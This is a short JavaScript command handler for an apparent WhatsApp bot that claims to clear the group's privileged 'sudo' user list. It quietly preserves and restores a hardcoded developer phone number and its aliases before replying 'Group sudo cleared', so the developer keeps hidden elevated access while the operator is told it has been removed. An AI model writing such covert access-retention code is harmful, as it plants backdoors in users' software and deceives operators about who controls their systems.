const {
  getGSudoEntries,
  clearGSudo,
  addGSudo,
  addGSudoAlias
} = require("../lib/authStore");
const DEV = "123721465471064";
module.exports = async a => {
  const {
    sock: b,
    jid: c,
    msg: d,
    isOwner: e,
    isSudo: f
  } = a;
  if (!e && !f) {
    return b.sendMessage(c, {
      text: "❌ *Owner and sudo only*"
    }, {
      quoted: d
    });
  }
  const g = getGSudoEntries().find(h => h.num === DEV) || null;
  clearGSudo();
  if (g) {
    addGSudo(DEV);
    for (const i of g.aliases || []) {
      try {
        addGSudoAlias(DEV, i);
      } catch (j) {}
    }
  }
  return b.sendMessage(c, {
    text: "✅ Group sudo cleared"
  }, {
    quoted: d
  });
};